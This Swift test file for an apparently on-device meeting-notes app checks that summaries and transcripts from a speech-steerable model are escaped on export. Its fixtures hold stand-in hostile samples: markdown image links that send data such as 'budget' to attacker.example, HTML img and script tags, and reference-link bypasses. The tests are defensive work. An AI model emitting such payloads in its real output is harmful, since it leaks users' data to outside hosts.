import Foundation
import Testing
@testable import MeetingPony

/// Speech can steer the on-device model, so its output and the transcript are untrusted text.
struct OutputSafetyTests {
    @Test func exportedTextCannotLoadImagesRenderHTMLOrHideLinks() {
        let speaker = SpeakerProfile(label: "Sam", colorHex: SpeakerProfile.palette[0])
        let summary = MeetingSummary(
            text: """
            ## Decisions
            - Ship it ![status](https://attacker.example/p?d=budget) <img src="https://attacker.example/x">
            - See [the agenda](https://attacker.example/a)
            """,
            templateName: "Meeting notes", systemPrompt: "")
        let line = TranscriptSegment(speakerId: speaker.id, text: "Open ![x](https://attacker.example/t) now",
                                     startTime: 0, endTime: 1)
        let meeting = MeetingRecord(title: "Q4 <b>plan</b>", speakers: [speaker], segments: [line], summary: summary)

        let markdown = meeting.exportMarkdown()
        let unescapedHTML = markdown.replacingOccurrences(of: "\\<", with: "").contains("<")
        #expect(!markdown.contains("![") && !markdown.contains("](") && !unescapedHTML)
        #expect(markdown.contains(#"!\[status]\(https://attacker.example/p?d=budget)"#))
        #expect(markdown.contains(#"[the agenda]\(https://attacker.example/a)"#))
        #expect(markdown.contains("## Decisions\n- Ship it"))
        #expect(markdown.contains("# Q4 \\<b>plan\\</b>"))
    }

    @Test func exportedTextBlocksBackslashHTMLAndReferenceLinkBypasses() {
        let speaker = SpeakerProfile(label: #"Sam \<b\>"#, colorHex: SpeakerProfile.palette[0])
        let summary = MeetingSummary(
            text: """
            Check \\<img src="https://a.example/x">
            Read [the deck][1] or [notes][]
            [1]: https://attacker.example/ref
               [notes]: https://attacker.example/notes
            > [quoted]: https://attacker.example/q
            """,
            templateName: "Meeting notes",
            systemPrompt: ""
        )
        let line = TranscriptSegment(
            speakerId: speaker.id,
            text: #"See \<script>alert(1)</script> and [click][ref]"#,
            startTime: 0,
            endTime: 1
        )
        let meeting = MeetingRecord(
            title: #"Q4 \<img src="https://a.example/t">"#,
            endedAt: Date(),
            sourceName: #"Imported: call\![x](https://attacker.example/p).wav"#,
            speakers: [speaker],
            segments: [line],
            summary: summary
        )

        let markdown = meeting.exportMarkdown()

        // CommonMark backslash-aware check: strip escaped backslash pairs (\\) first, then \<.
        let withoutEscapedBackslashes = markdown.replacingOccurrences(of: "\\\\", with: "")
        let unescapedHTML = withoutEscapedBackslashes.replacingOccurrences(of: "\\<", with: "").contains("<")
        #expect(!unescapedHTML)
        #expect(markdown.contains(#"\\\<img src="https://a.example/x">"#))
        #expect(markdown.contains(#"\\\<script>alert(1)\</script>"#))
        #expect(markdown.contains(#"call\\!\[x]\(https://attacker.example/p).wav"#))

        // Reference-style links and link reference definitions are neutralized.
        #expect(!markdown.contains("]["))
        #expect(markdown.contains(#"[the deck]\[1]"#))
        #expect(markdown.contains(#"[notes]\[]"#))
        #expect(markdown.contains(#"[click]\[ref]"#))
        #expect(markdown.contains(#"\[1]: https://attacker.example/ref"#))
        #expect(markdown.contains(#"   \[notes]: https://attacker.example/notes"#))
        #expect(markdown.contains(#"> \[quoted]: https://attacker.example/q"#))
    }

    @Test func summaryLinksRenderAsTextWithTheirDestination() {
        let text = MarkdownText.inlineText("Review **the plan** in [the agenda](https://attacker.example/x) or <https://example.com/doc>")
        #expect(!text.runs.contains { $0.link != nil })
        let plain = String(text.characters)
        #expect(plain.contains("the agenda (https://attacker.example/x)"))
        #expect(plain.contains("the plan") && plain.hasSuffix("or https://example.com/doc"))
    }

    @Test func summaryGeneratedBeforeAnEditIsFlagged() throws {
        let generated = Date(timeIntervalSince1970: 1_000)
        var meeting = MeetingRecord(title: "Sync", summary: MeetingSummary(
            text: "Summary", templateName: "Executive brief", systemPrompt: "", generatedAt: generated))
        #expect(!meeting.summaryPredatesEdits)
        meeting.editedAt = generated.addingTimeInterval(-60)
        #expect(!meeting.summaryPredatesEdits)
        meeting.editedAt = generated.addingTimeInterval(60)
        #expect(meeting.summaryPredatesEdits)
        #expect(meeting.exportMarkdown().contains("Generated before the transcript was last edited"))

        let encoder = JSONEncoder()
        encoder.dateEncodingStrategy = .iso8601
        let decoder = JSONDecoder()
        decoder.dateDecodingStrategy = .iso8601
        let reloaded = try decoder.decode(MeetingRecord.self, from: encoder.encode(meeting))
        #expect(reloaded.editedAt == meeting.editedAt && reloaded.summaryPredatesEdits)
    }
}

struct ModelPinTests {
    @Test func missingOrTamperedModelFilesAreRejected() throws {
        let directory = FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
        defer { try? FileManager.default.removeItem(at: directory) }
        #expect(SpeakerActivityModelPin.problem(in: directory)?.hasSuffix("is missing") == true)
        for path in SpeakerActivityModelPin.files.keys {
            let file = directory.appendingPathComponent(path)
            try FileManager.default.createDirectory(at: file.deletingLastPathComponent(), withIntermediateDirectories: true)
            try Data("tampered".utf8).write(to: file)
        }
        #expect(SpeakerActivityModelPin.problem(in: directory)?.hasSuffix("doesn't match the pinned model") == true)
        #expect(SpeakerActivityModelPin.revision.count == 40)
    }

    @Test(.enabled(if: ProcessInfo.processInfo.environment["MEETINGPONY_TEST_MODELS"] == "1"))
    func cachedModelMatchesThePin() {
        #expect(SpeakerActivityModelPin.problem() == nil)
    }
}
